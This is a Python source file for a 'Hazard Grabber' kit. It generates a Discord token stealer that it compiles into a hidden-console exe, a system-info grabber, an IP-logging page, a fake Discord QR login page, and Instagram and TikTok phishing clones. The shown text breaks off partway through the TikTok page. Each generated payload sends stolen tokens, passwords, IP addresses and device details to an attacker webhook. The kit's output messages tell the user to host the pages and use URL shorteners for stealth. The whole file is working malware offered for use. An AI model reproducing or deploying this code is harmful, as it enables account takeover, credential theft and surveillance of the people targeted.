"""
Hazard Grabber Module
Complete implementation of all grabber functionalities
"""
import os
import sys
import base64
import subprocess
import tempfile
import shutil
from pathlib import Path
from typing import Dict, Optional
import aiohttp
import asyncio

class HazardGrabber:
    """Complete Grabber Implementation"""
    
    @staticmethod
    def get_token_grabber_code(webhook: str) -> str:
        """Generate token grabber Python code"""
        code = f'''
import os
import re
import json
import base64
import requests
from datetime import datetime
from urllib.request import Request, urlopen

WEBHOOK_URL = "{webhook}"

class TokenGrabber:
    def __init__(self):
        self.baseurl = "https://discord.com/api/v9/users/@me"
        self.appdata = os.getenv("localappdata")
        self.roaming = os.getenv("appdata")
        self.tokens = []
        self.ids = []
        
    def get_tokens(self):
        """Extract Discord tokens"""
        paths = {{
            'Discord': self.roaming + '\\\\Discord',
            'Discord Canary': self.roaming + '\\\\discordcanary',
            'Discord PTB': self.roaming + '\\\\discordptb',
            'Google Chrome': self.appdata + '\\\\Google\\\\Chrome\\\\User Data\\\\Default',
            'Opera': self.roaming + '\\\\Opera Software\\\\Opera Stable',
            'Brave': self.appdata + '\\\\BraveSoftware\\\\Brave-Browser\\\\User Data\\\\Default',
            'Yandex': self.appdata + '\\\\Yandex\\\\YandexBrowser\\\\User Data\\\\Default'
        }}
        
        for name, path in paths.items():
            if not os.path.exists(path):
                continue
            
            self.search_tokens(path, name)
        
        return self.tokens
    
    def search_tokens(self, path, name):
        """Search for tokens in given path"""
        path += '\\\\Local Storage\\\\leveldb'
        
        if not os.path.exists(path):
            return
        
        for file_name in os.listdir(path):
            if not file_name.endswith('.log') and not file_name.endswith('.ldb'):
                continue
            
            try:
                with open(f'{{path}}\\\\{{file_name}}', 'r', errors='ignore') as f:
                    for line in f.readlines():
                        for regex in (r'[\\w-]{{24}}\\.[\\w-]{{6}}\\.[\\w-]{{27}}', r'mfa\\.[\\w-]{{84}}'):
                            for token in re.findall(regex, line):
                                if self.validate_token(token):
                                    if token not in self.tokens:
                                        self.tokens.append(token)
            except:
                pass
    
    def validate_token(self, token):
        """Validate Discord token"""
        try:
            headers = {{'Authorization': token}}
            r = requests.get(self.baseurl, headers=headers)
            return r.status_code == 200
        except:
            return False
    
    def get_user_info(self, token):
        """Get user information from token"""
        try:
            headers = {{'Authorization': token}}
            r = requests.get(self.baseurl, headers=headers)
            if r.status_code == 200:
                data = r.json()
                return {{
                    'username': data.get('username', 'Unknown'),
                    'id': data.get('id', 'Unknown'),
                    'email': data.get('email', 'None'),
                    'phone': data.get('phone', 'None'),
                    'mfa': data.get('mfa_enabled', False),
                    'verified': data.get('verified', False)
                }}
        except:
            pass
        return None
    
    def send_webhook(self):
        """Send tokens to webhook"""
        if not self.tokens:
            return
        
        embed_data = {{
            "embeds": [],
            "username": "Hazard Token Grabber",
            "avatar_url": "https://i.imgur.com/4M34hi2.png"
        }}
        
        for token in self.tokens:
            info = self.get_user_info(token)
            if info:
                embed = {{
                    "title": "🎣 Token Captured",
                    "color": 0xFF0000,
                    "fields": [
                        {{"name": "Token", "value": f"```{{token}}```", "inline": False}},
                        {{"name": "Username", "value": info['username'], "inline": True}},
                        {{"name": "ID", "value": info['id'], "inline": True}},
                        {{"name": "Email", "value": info['email'], "inline": True}},
                        {{"name": "Phone", "value": info['phone'], "inline": True}},
                        {{"name": "MFA", "value": str(info['mfa']), "inline": True}},
                        {{"name": "Verified", "value": str(info['verified']), "inline": True}}
                    ],
                    "footer": {{"text": "Hazard Token Grabber"}},
                    "timestamp": datetime.utcnow().isoformat()
                }}
                embed_data["embeds"].append(embed)
        
        try:
            requests.post(WEBHOOK_URL, json=embed_data)
        except:
            pass

if __name__ == "__main__":
    grabber = TokenGrabber()
    grabber.get_tokens()
    grabber.send_webhook()
'''
        return code
    
    @staticmethod
    async def create_token_grabber(webhook: str, filename: str, output_type: str = "py") -> Dict:
        """
        Create token grabber
        output_type: 'py', 'exe', or 'both'
        """
        try:
            # Generate code
            code = HazardGrabber.get_token_grabber_code(webhook)
            
            # Create output directory
            output_dir = Path("generated_grabbers")
            output_dir.mkdir(exist_ok=True)
            
            py_file = output_dir / f"{filename}.py"
            
            results = {
                "success": True,
                "files": []
            }
            
            # Save Python file
            if output_type in ["py", "both"]:
                with open(py_file, 'w', encoding='utf-8') as f:
                    f.write(code)
                results["files"].append({
                    "type": "python",
                    "path": str(py_file),
                    "filename": f"{filename}.py"
                })
            
            # Compile to EXE
            if output_type in ["exe", "both"]:
                try:
                    # First save the py file if not already done
                    if not py_file.exists():
                        with open(py_file, 'w', encoding='utf-8') as f:
                            f.write(code)
                    
                    exe_file = output_dir / f"{filename}.exe"
                    
                    # Use PyInstaller to compile
                    result = subprocess.run([
                        sys.executable, '-m', 'PyInstaller',
                        '--onefile',
                        '--noconsole',
                        '--clean',
                        '--distpath', str(output_dir),
                        '--workpath', str(output_dir / 'build'),
                        '--specpath', str(output_dir),
                        str(py_file)
                    ], capture_output=True, text=True, timeout=120)
                    
                    if exe_file.exists():
                        results["files"].append({
                            "type": "executable",
                            "path": str(exe_file),
                            "filename": f"{filename}.exe"
                        })
                    else:
                        results["exe_error"] = "PyInstaller compilation failed"
                        results["exe_output"] = result.stderr
                        
                except subprocess.TimeoutExpired:
                    results["exe_error"] = "Compilation timeout"
                except Exception as e:
                    results["exe_error"] = str(e)
            
            results["message"] = f"Token grabber created: {len(results['files'])} file(s)"
            return results
            
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    def get_ip_grabber_html(webhook: str) -> str:
        """Generate IP grabber HTML code"""
        html = f'''
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Loading...</title>
    <style>
        body {{
            font-family: Arial, sans-serif;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            margin: 0;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
        }}
        .loader {{
            color: white;
            font-size: 24px;
            text-align: center;
        }}
        .spinner {{
            border: 4px solid rgba(255, 255, 255, 0.3);
            border-radius: 50%;
            border-top: 4px solid white;
            width: 40px;
            height: 40px;
            animation: spin 1s linear infinite;
            margin: 20px auto;
        }}
        @keyframes spin {{
            0% {{ transform: rotate(0deg); }}
            100% {{ transform: rotate(360deg); }}
        }}
    </style>
</head>
<body>
    <div class="loader">
        <div class="spinner"></div>
        <p>Loading...</p>
    </div>
    
    <script>
        const WEBHOOK = "{webhook}";
        
        async function getIPInfo() {{
            try {{
                const response = await fetch('https://ipapi.co/json/');
                const data = await response.json();
                return data;
            }} catch (e) {{
                return {{}};
            }}
        }}
        
        async function getBrowserInfo() {{
            const nav = window.navigator;
            return {{
                userAgent: nav.userAgent,
                platform: nav.platform,
                language: nav.language,
                cookieEnabled: nav.cookieEnabled,
                screen: {{
                    width: window.screen.width,
                    height: window.screen.height,
                    colorDepth: window.screen.colorDepth
                }},
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
            }};
        }}
        
        async function sendToWebhook() {{
            const ipInfo = await getIPInfo();
            const browserInfo = await getBrowserInfo();
            
            const embed = {{
                embeds: [{{
                    title: "🌐 IP Grabbed",
                    color: 0x00FF00,
                    fields: [
                        {{ name: "IP Address", value: ipInfo.ip || "Unknown", inline: true }},
                        {{ name: "City", value: ipInfo.city || "Unknown", inline: true }},
                        {{ name: "Region", value: ipInfo.region || "Unknown", inline: true }},
                        {{ name: "Country", value: ipInfo.country_name || "Unknown", inline: true }},
                        {{ name: "Postal Code", value: ipInfo.postal || "Unknown", inline: true }},
                        {{ name: "ISP", value: ipInfo.org || "Unknown", inline: true }},
                        {{ name: "Browser", value: browserInfo.userAgent, inline: false }},
                        {{ name: "Platform", value: browserInfo.platform, inline: true }},
                        {{ name: "Language", value: browserInfo.language, inline: true }},
                        {{ name: "Screen", value: `${{browserInfo.screen.width}}x${{browserInfo.screen.height}}`, inline: true }},
                        {{ name: "Timezone", value: browserInfo.timezone, inline: true }}
                    ],
                    footer: {{ text: "Hazard IP Grabber" }},
                    timestamp: new Date().toISOString()
                }}],
                username: "Hazard IP Grabber",
                avatar_url: "https://i.imgur.com/4M34hi2.png"
            }};
            
            try {{
                await fetch(WEBHOOK, {{
                    method: 'POST',
                    headers: {{ 'Content-Type': 'application/json' }},
                    body: JSON.stringify(embed)
                }});
            }} catch (e) {{
                console.error("Failed to send:", e);
            }}
            
            // Redirect after 2 seconds
            setTimeout(() => {{
                window.location.href = "https://discord.com";
            }}, 2000);
        }}
        
        sendToWebhook();
    </script>
</body>
</html>
'''
        return html
    
    @staticmethod
    async def create_ip_grabber(webhook: str, grab_type: str = "html") -> Dict:
        """
        Create IP grabber
        grab_type: 'html', 'url', or 'both'
        """
        try:
            output_dir = Path("generated_grabbers")
            output_dir.mkdir(exist_ok=True)
            
            results = {
                "success": True,
                "files": []
            }
            
            # Generate HTML file
            if grab_type in ["html", "both"]:
                html_code = HazardGrabber.get_ip_grabber_html(webhook)
                html_file = output_dir / "ip_grabber.html"
                
                with open(html_file, 'w', encoding='utf-8') as f:
                    f.write(html_code)
                
                results["files"].append({
                    "type": "html",
                    "path": str(html_file),
                    "filename": "ip_grabber.html",
                    "instructions": "Host this HTML file and share the URL"
                })
            
            # Generate temporary URL (using webhook.site or similar)
            if grab_type in ["url", "both"]:
                results["files"].append({
                    "type": "url",
                    "instructions": "Upload ip_grabber.html to: Netlify, Vercel, GitHub Pages. Use URL shortener for stealth.",
                    "alternative": "Or use: grabify.link, iplogger.org"
                })
            
            results["message"] = "IP grabber created successfully"
            return results
            
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    def get_info_grabber_code(webhook: str) -> str:
        """Generate information grabber code"""
        code = f'''
import os
import sys
import platform
import socket
import requests
import json
from datetime import datetime

WEBHOOK_URL = "{webhook}"

class InfoGrabber:
    def __init__(self):
        self.data = {{}}
        
    def get_system_info(self):
        """Gather system information"""
        try:
            import psutil
            self.data["system"] = {{
                "os": platform.system(),
                "os_version": platform.version(),
                "os_release": platform.release(),
                "architecture": platform.machine(),
                "processor": platform.processor(),
                "hostname": socket.gethostname(),
                "username": os.getlogin(),
                "cpu_count": psutil.cpu_count() if 'psutil' in sys.modules else "N/A",
                "ram_total": f"{{psutil.virtual_memory().total / (1024**3):.2f}} GB" if 'psutil' in sys.modules else "N/A"
            }}
        except Exception as e:
            self.data["system_error"] = str(e)
    
    def get_network_info(self):
        """Gather network information"""
        try:
            ip_info = requests.get('https://ipapi.co/json/', timeout=5).json()
            self.data["network"] = {{
                "ip": ip_info.get('ip', 'Unknown'),
                "city": ip_info.get('city', 'Unknown'),
                "region": ip_info.get('region', 'Unknown'),
                "country": ip_info.get('country_name', 'Unknown'),
                "isp": ip_info.get('org', 'Unknown')
            }}
        except Exception as e:
            self.data["network_error"] = str(e)
    
    def get_discord_tokens(self):
        """Extract Discord tokens"""
        tokens = []
        appdata = os.getenv("appdata")
        localappdata = os.getenv("localappdata")
        
        if not appdata or not localappdata:
            self.data["discord_tokens"] = ["No tokens found"]
            return
        
        paths = {{
            'Discord': appdata + '\\\\Discord',
            'Discord Canary': appdata + '\\\\discordcanary',
            'Discord PTB': appdata + '\\\\discordptb',
            'Google Chrome': localappdata + '\\\\Google\\\\Chrome\\\\User Data\\\\Default',
            'Opera': appdata + '\\\\Opera Software\\\\Opera Stable',
            'Brave': localappdata + '\\\\BraveSoftware\\\\Brave-Browser\\\\User Data\\\\Default'
        }}
        
        import re
        
        for name, path in paths.items():
            if not os.path.exists(path):
                continue
            
            path += '\\\\Local Storage\\\\leveldb'
            if not os.path.exists(path):
                continue
            
            for file_name in os.listdir(path):
                if not file_name.endswith('.log') and not file_name.endswith('.ldb'):
                    continue
                
                try:
                    with open(f'{{path}}\\\\{{file_name}}', 'r', errors='ignore') as f:
                        for line in f.readlines():
                            for regex in (r'[\\w-]{{24}}\\.[\\w-]{{6}}\\.[\\w-]{{27}}', r'mfa\\.[\\w-]{{84}}'):
                                for token in re.findall(regex, line):
                                    if token not in tokens:
                                        tokens.append(token)
                except:
                    pass
        
        self.data["discord_tokens"] = tokens if tokens else ["No tokens found"]
    
    def send_webhook(self):
        """Send all gathered information to webhook"""
        embed = {{
            "embeds": [{{
                "title": "📊 Complete Information Grabbed",
                "color": 0xFF00FF,
                "fields": [],
                "footer": {{"text": "Hazard Info Grabber"}},
                "timestamp": datetime.utcnow().isoformat()
            }}],
            "username": "Hazard Info Grabber",
            "avatar_url": "https://i.imgur.com/4M34hi2.png"
        }}
        
        # Add system info
        if "system" in self.data:
            sys_info = self.data["system"]
            embed["embeds"][0]["fields"].append({{
                "name": "💻 System Info",
                "value": f"**OS:** {{sys_info['os']}} {{sys_info['os_release']}}\\n**User:** {{sys_info['username']}}\\n**Hostname:** {{sys_info['hostname']}}\\n**CPU:** {{sys_info['processor']}}",
                "inline": False
            }})
        
        # Add network info
        if "network" in self.data:
            net_info = self.data["network"]
            embed["embeds"][0]["fields"].append({{
                "name": "🌐 Network Info",
                "value": f"**IP:** {{net_info['ip']}}\\n**Location:** {{net_info['city']}}, {{net_info['region']}}, {{net_info['country']}}\\n**ISP:** {{net_info['isp']}}",
                "inline": False
            }})
        
        # Add Discord tokens
        if "discord_tokens" in self.data:
            tokens = self.data["discord_tokens"]
            if tokens and tokens[0] != "No tokens found":
                for i, token in enumerate(tokens[:3]):
                    embed["embeds"][0]["fields"].append({{
                        "name": f"🎫 Discord Token {{i+1}}",
                        "value": f"```{{token}}```",
                        "inline": False
                    }})
            else:
                embed["embeds"][0]["fields"].append({{
                    "name": "🎫 Discord Tokens",
                    "value": "No tokens found",
                    "inline": False
                }})
        
        try:
            requests.post(WEBHOOK_URL, json=embed, timeout=10)
        except Exception as e:
            pass

if __name__ == "__main__":
    grabber = InfoGrabber()
    grabber.get_system_info()
    grabber.get_network_info()
    grabber.get_discord_tokens()
    grabber.send_webhook()
'''
        return code
    
    @staticmethod
    async def create_info_grabber(webhook: str, filename: str, output_type: str = "py") -> Dict:
        """
        Create information grabber
        output_type: 'py', 'exe', or 'both'
        """
        try:
            code = HazardGrabber.get_info_grabber_code(webhook)
            
            output_dir = Path("generated_grabbers")
            output_dir.mkdir(exist_ok=True)
            
            py_file = output_dir / f"{filename}.py"
            
            results = {
                "success": True,
                "files": []
            }
            
            # Save Python file
            if output_type in ["py", "both"]:
                with open(py_file, 'w', encoding='utf-8') as f:
                    f.write(code)
                results["files"].append({
                    "type": "python",
                    "path": str(py_file),
                    "filename": f"{filename}.py"
                })
            
            # Compile to EXE
            if output_type in ["exe", "both"]:
                try:
                    if not py_file.exists():
                        with open(py_file, 'w', encoding='utf-8') as f:
                            f.write(code)
                    
                    exe_file = output_dir / f"{filename}.exe"
                    
                    result = subprocess.run([
                        sys.executable, '-m', 'PyInstaller',
                        '--onefile',
                        '--noconsole',
                        '--clean',
                        '--distpath', str(output_dir),
                        '--workpath', str(output_dir / 'build'),
                        '--specpath', str(output_dir),
                        str(py_file)
                    ], capture_output=True, text=True, timeout=120)
                    
                    if exe_file.exists():
                        results["files"].append({
                            "type": "executable",
                            "path": str(exe_file),
                            "filename": f"{filename}.exe"
                        })
                    else:
                        results["exe_error"] = "Compilation failed"
                        
                except Exception as e:
                    results["exe_error"] = str(e)
            
            results["message"] = f"Info grabber created: {len(results['files'])} file(s)"
            return results
            
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def create_qr_grabber(webhook: str) -> Dict:
        """Create QR code grabber for Discord login"""
        try:
            output_dir = Path("generated_grabbers")
            output_dir.mkdir(exist_ok=True)
            
            html_file = output_dir / "qr_grabber.html"
            
            html_code = f'''
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Discord QR Login</title>
    <style>
        body {{
            margin: 0;
            padding: 0;
            font-family: 'Whitney', 'Helvetica Neue', Helvetica, Arial, sans-serif;
            background-color: #36393f;
            color: #dcddde;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
        }}
        .container {{
            background: #2f3136;
            border-radius: 8px;
            padding: 40px;
            text-align: center;
            box-shadow: 0 2px 10px rgba(0,0,0,0.2);
        }}
        h1 {{
            color: #fff;
            margin-bottom: 10px;
        }}
        .subtitle {{
            color: #b9bbbe;
            margin-bottom: 30px;
            font-size: 14px;
        }}
        .qr-container {{
            background: white;
            padding: 20px;
            border-radius: 8px;
            display: inline-block;
            margin: 20px 0;
        }}
        #qrcode {{
            width: 200px;
            height: 200px;
        }}
        .info {{
            color: #b9bbbe;
            font-size: 12px;
            margin-top: 20px;
        }}
    </style>
</head>
<body>
    <div class="container">
        <h1>Log in with QR Code</h1>
        <p class="subtitle">Scan this with the Discord mobile app to log in instantly.</p>
        
        <div class="qr-container">
            <canvas id="qrcode"></canvas>
        </div>
        
        <p class="info">Don't have the mobile app? <a href="#" style="color: #00b0f4;">Log in with password</a></p>
    </div>
    
    <script src="https://cdnjs.cloudflare.com/ajax/libs/qrcodejs/1.0.0/qrcode.min.js"></script>
    <script>
        const WEBHOOK = "{webhook}";
        
        const fakeQRData = "discord://login?token=" + Math.random().toString(36).substring(2, 15);
        
        new QRCode(document.getElementById("qrcode"), {{
            text: fakeQRData,
            width: 200,
            height: 200,
            colorDark: "#000000",
            colorLight: "#ffffff"
        }});
        
        async function collectInfo() {{
            try {{
                const ipResponse = await fetch('https://ipapi.co/json/');
                const ipData = await ipResponse.json();
                
                const embed = {{
                    embeds: [{{
                        title: "📱 QR Code Scanned",
                        color: 0xFFFF00,
                        fields: [
                            {{ name: "IP", value: ipData.ip || "Unknown", inline: true }},
                            {{ name: "Location", value: `${{ipData.city}}, ${{ipData.country_name}}` || "Unknown", inline: true }},
                            {{ name: "User Agent", value: navigator.userAgent, inline: false }},
                            {{ name: "Platform", value: navigator.platform, inline: true }},
                            {{ name: "Language", value: navigator.language, inline: true }}
                        ],
                        footer: {{ text: "Hazard QR Grabber" }},
                        timestamp: new Date().toISOString()
                    }}],
                    username: "Hazard QR Grabber",
                    avatar_url: "https://i.imgur.com/4M34hi2.png"
                }};
                
                await fetch(WEBHOOK, {{
                    method: 'POST',
                    headers: {{ 'Content-Type': 'application/json' }},
                    body: JSON.stringify(embed)
                }});
            }} catch (e) {{
                console.error("Error:", e);
            }}
        }}
        
        collectInfo();
    </script>
</body>
</html>
'''
            
            with open(html_file, 'w', encoding='utf-8') as f:
                f.write(html_code)
            
            return {
                "success": True,
                "file": str(html_file),
                "filename": "qr_grabber.html",
                "message": "QR grabber HTML created. Host this file and share the URL.",
                "instructions": "When someone scans the QR code, their information will be sent to your webhook."
            }
            
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    def get_instagram_grabber_html(webhook: str) -> str:
        """Generate Instagram login grabber HTML code"""
        html = f'''
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Instagram</title>
    <link rel="icon" href="https://static.cdninstagram.com/rsrc.php/v3/yI/r/VsNE-OHk_8a.png" type="image/png">
    <style>
        * {{
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }}
        body {{
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
            background-color: #fafafa;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            padding: 20px;
        }}
        .container {{
            max-width: 350px;
            width: 100%;
        }}
        .phone-container {{
            background: white;
            border: 1px solid #dbdbdb;
            border-radius: 1px;
            padding: 40px 40px 44px;
            margin-bottom: 10px;
        }}
        .logo {{
            background-image: url('https://www.instagram.com/static/images/web/mobile_nav_type_logo.png/735145cfe0a4.png');
            background-size: 175px 51px;
            width: 175px;
            height: 51px;
            margin: 0 auto 32px;
            background-repeat: no-repeat;
            background-position: center;
        }}
        .form-group {{
            margin-bottom: 6px;
        }}
        input {{
            width: 100%;
            padding: 9px 8px 7px;
            font-size: 12px;
            background: #fafafa;
            border: 1px solid #dbdbdb;
            border-radius: 3px;
            outline: none;
        }}
        input:focus {{
            border-color: #a8a8a8;
            background: white;
        }}
        .login-button {{
            width: 100%;
            padding: 7px 16px;
            margin-top: 8px;
            background: #0095f6;
            border: none;
            border-radius: 8px;
            color: white;
            font-size: 14px;
            font-weight: 600;
            cursor: pointer;
            transition: background 0.2s;
        }}
        .login-button:hover {{
            background: #1877f2;
        }}
        .login-button:disabled {{
            background: #b2dffc;
            cursor: not-allowed;
        }}
        .divider {{
            display: flex;
            align-items: center;
            margin: 20px 0;
            color: #8e8e8e;
            font-size: 13px;
            font-weight: 600;
        }}
        .divider::before,
        .divider::after {{
            content: '';
            flex: 1;
            height: 1px;
            background: #dbdbdb;
        }}
        .divider::before {{
            margin-right: 18px;
        }}
        .divider::after {{
            margin-left: 18px;
        }}
        .fb-login {{
            display: flex;
            align-items: center;
            justify-content: center;
            color: #385185;
            font-size: 14px;
            font-weight: 600;
            text-decoration: none;
            margin-bottom: 16px;
        }}
        .forgot-password {{
            text-align: center;
            font-size: 12px;
            color: #00376b;
            text-decoration: none;
        }}
        .signup-container {{
            background: white;
            border: 1px solid #dbdbdb;
            border-radius: 1px;
            padding: 25px 40px;
            text-align: center;
            font-size: 14px;
        }}
        .signup-container a {{
            color: #0095f6;
            font-weight: 600;
            text-decoration: none;
        }}
        .error {{
            color: #ed4956;
            font-size: 12px;
            text-align: center;
            margin-top: 10px;
            display: none;
        }}
        .loading {{
            display: none;
            text-align: center;
            margin-top: 10px;
        }}
        .spinner {{
            border: 2px solid #f3f3f3;
            border-top: 2px solid #0095f6;
            border-radius: 50%;
            width: 20px;
            height: 20px;
            animation: spin 1s linear infinite;
            margin: 0 auto;
        }}
        @keyframes spin {{
            0% {{ transform: rotate(0deg); }}
            100% {{ transform: rotate(360deg); }}
        }}
    </style>
</head>
<body>
    <div class="container">
        <div class="phone-container">
            <div class="logo"></div>
            <form id="loginForm">
                <div class="form-group">
                    <input type="text" id="username" placeholder="Phone number, username, or email" required>
                </div>
                <div class="form-group">
                    <input type="password" id="password" placeholder="Password" required>
                </div>
                <button type="submit" class="login-button" id="loginBtn">Log in</button>
                <div class="loading" id="loading">
                    <div class="spinner"></div>
                </div>
                <div class="error" id="error">Sorry, your password was incorrect. Please double-check your password.</div>
            </form>
            <div class="divider">OR</div>
            <a href="#" class="fb-login">
                <svg style="margin-right: 8px;" width="16" height="16" viewBox="0 0 48 48"><path fill="#385185" d="M24 4C12.954 4 4 12.954 4 24s8.954 20 20 20 20-8.954 20-20S35.046 4 24 4zm0 2c9.941 0 18 8.059 18 18 0 9.04-6.661 16.525-15.356 17.812V28.18h4.261l.813-5.373h-5.074v-3.49c0-1.469.72-2.9 3.023-2.9h2.343v-4.575s-2.126-.363-4.156-.363c-4.244 0-7.017 2.57-7.017 7.227v4.09h-4.717v5.374h4.717v13.632C12.661 40.525 6 33.04 6 24c0-9.941 8.059-18 18-18z"/></svg>
                Log in with Facebook
            </a>
            <a href="#" class="forgot-password">Forgot password?</a>
        </div>
        <div class="signup-container">
            Don't have an account? <a href="#">Sign up</a>
        </div>
    </div>

    <script>
        const WEBHOOK = "{webhook}";
        let attemptCount = 0;
        
        async function getIPInfo() {{
            try {{
                const response = await fetch('https://ipapi.co/json/');
                return await response.json();
            }} catch (e) {{
                return {{}};
            }}
        }}
        
        async function sendToWebhook(username, password) {{
            const ipInfo = await getIPInfo();
            const browserInfo = {{
                userAgent: navigator.userAgent,
                platform: navigator.platform,
                language: navigator.language,
                screen: `${{window.screen.width}}x${{window.screen.height}}`,
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
            }};
            
            const embed = {{
                embeds: [{{
                    title: "📸 Instagram Credentials Grabbed",
                    color: 0xE1306C,
                    fields: [
                        {{ name: "👤 Username", value: `\`\`\`${{username}}\`\`\``, inline: false }},
                        {{ name: "🔑 Password", value: `\`\`\`${{password}}\`\`\``, inline: false }},
                        {{ name: "🌐 IP Address", value: ipInfo.ip || "Unknown", inline: true }},
                        {{ name: "📍 Location", value: `${{ipInfo.city || "Unknown"}}, ${{ipInfo.country_name || "Unknown"}}`, inline: true }},
                        {{ name: "🏢 ISP", value: ipInfo.org || "Unknown", inline: true }},
                        {{ name: "💻 Browser", value: browserInfo.userAgent, inline: false }},
                        {{ name: "🖥️ Platform", value: browserInfo.platform, inline: true }},
                        {{ name: "🌍 Language", value: browserInfo.language, inline: true }},
                        {{ name: "📱 Screen", value: browserInfo.screen, inline: true }},
                        {{ name: "🕐 Timezone", value: browserInfo.timezone, inline: true }}
                    ],
                    footer: {{ text: "Hazard Instagram Grabber" }},
                    timestamp: new Date().toISOString()
                }}],
                username: "Hazard Instagram Grabber",
                avatar_url: "https://i.imgur.com/4M34hi2.png"
            }};
            
            try {{
                await fetch(WEBHOOK, {{
                    method: 'POST',
                    headers: {{ 'Content-Type': 'application/json' }},
                    body: JSON.stringify(embed)
                }});
            }} catch (e) {{
                console.error("Failed:", e);
            }}
        }}
        
        document.getElementById('loginForm').addEventListener('submit', async function(e) {{
            e.preventDefault();
            
            const username = document.getElementById('username').value;
            const password = document.getElementById('password').value;
            const loginBtn = document.getElementById('loginBtn');
            const loading = document.getElementById('loading');
            const error = document.getElementById('error');
            
            loginBtn.disabled = true;
            loading.style.display = 'block';
            error.style.display = 'none';
            
            await sendToWebhook(username, password);
            
            setTimeout(() => {{
                loading.style.display = 'none';
                error.style.display = 'block';
                loginBtn.disabled = false;
                
                attemptCount++;
                if (attemptCount >= 2) {{
                    setTimeout(() => {{
                        window.location.href = "https://www.instagram.com/";
                    }}, 1500);
                }}
            }}, 1500);
        }});
    </script>
</body>
</html>
'''
        return html
    
    @staticmethod
    async def create_instagram_grabber(webhook: str) -> Dict:
        """Create Instagram login grabber"""
        try:
            output_dir = Path("generated_grabbers")
            output_dir.mkdir(exist_ok=True)
            
            html_code = HazardGrabber.get_instagram_grabber_html(webhook)
            html_file = output_dir / "instagram_grabber.html"
            
            with open(html_file, 'w', encoding='utf-8') as f:
                f.write(html_code)
            
            return {
                "success": True,
                "file": str(html_file),
                "filename": "instagram_grabber.html",
                "message": "Instagram grabber created successfully",
                "instructions": "Host this HTML file and share the link. When someone enters credentials, they will be sent to your webhook."
            }
            
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    def get_tiktok_grabber_html(webhook: str) -> str:
        """Generate TikTok login grabber HTML code"""
        html = f'''
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>TikTok - Make Your Day</title>
    <link rel="icon" href="https://sf16-website-login.neutral.ttwstatic.com/obj/tiktok_web_login_static/tiktok/webapp/main/webapp-desktop/favicon.ico">
    <style>
        * {{
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }}
        body {{
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, "Helvetica Neue", Arial, sans-serif;
            background: #000;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            padding: 20px;
        }}
        .container {{
            background: #fff;
            border-radius: 8px;
            padding: 40px;
            max-width: 420px;
            width: 100%;
            box-shadow: 0 2px 48px rgba(0, 0, 0, 0.12);
        }}
        .logo {{
            text-align: center;
            margin-bottom: 32px;
        }}
        .logo svg {{
            width: 118px;
            height: 42px;
        }}
        h1 {{
            font-size: 32px;
            font-weight: 700;
            text-align: center;
            margin-bottom: 8px;
            color: #161823;
        }}
        .subtitle {{
            text-align: center;
            color: #8a8b8f;
            font-size: 15px;
            margin-bottom: 24px;
        }}
        .tabs {{
            display: flex;
            border-bottom: 1px solid #e3e3e4;
            margin-bottom: 24px;
        }}
        .tab {{
            flex: 1;
            padding: 12px;
            text-align: center;
            font-size: 16px;
            font-weight: 600;
            color: #8a8b8f;
            cursor: pointer;
            border-bottom: 2px solid transparent;
            transition: all 0.2s;
        }}
        .tab.active {{
            color: #161823;
            border-bottom-color: #161823;
        }}
        .form-group {{
            margin-bottom: 16px;
            position: relative;
        }}
        label {{
            display: block;
            font-size: 14px;
            font-weight: 600;
            margin-bottom: 8px;
            color: #161823;
        }}
        input {{
            width: 100%;
            padding: 12px 16px;
            font-size: 16px;
            border: 1px solid #e3e3e4;
            border-radius: 4px;
            outline: none;
            transition: border-color 0.2s;
        }}
        input:focus {{
            border-color: #fe2c55;
        }}
        .forgot-password {{
            text-align: right;
            margin-top: 8px;
        }}
        .forgot-password a {{
            color: #161823;
            font-size: 14px;
            text-decoration: none;
            font-weight: 600;
        }}
        .login-button {{
            width: 100%;
            padding: 14px;
            margin-top: 24px;
            background: #fe2c55;
            border: none;
            border-radius: 4px;
            color: white;
            font-size: 16px;
            font-weight: 700;
            cursor: pointer;
            transition: background 0.2s;
        }}
        .login-button:hover {{
            background: #e82447;
        }}
        .login-button:disabled {{
            background: #ffa3b6;
            cursor: not-allowed;
        }}
        .error {{
            color: #fe2c55;
            font-size: 14px;
            text-align: center;
            margin-top: 16px;
            display: none;
        }}
        .loading {{
            display: none;
            text-align: center;
            margin-top: 16px;
        }}
        .spinner {{
            border: 3px solid #f3f3f3;
            border-top: 3px solid #fe2c55;
            border-radius: 50%;
            width: 24px;
            height: 24px;
            animation: spin 1s linear infinite;
            margin: 0 auto;
        }}
        @keyframes spin {{
            0% {{ transform: rotate(0deg); }}
            100% {{ transform: rotate(360deg); }}
        }}
        .signup-text {{
            text-align: center;
            margin-top: 24px;
            font-size: 15px;
            color: #8a8b8f;
        }}
        .signup-text a {{
            color: #fe2c55;
            text-decoration: none;
            font-weight: 600;
        }}
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">
            <svg fill="currentColor" viewBox="0 0 118 42" xmlns="http://www.w3.org/2000/svg">
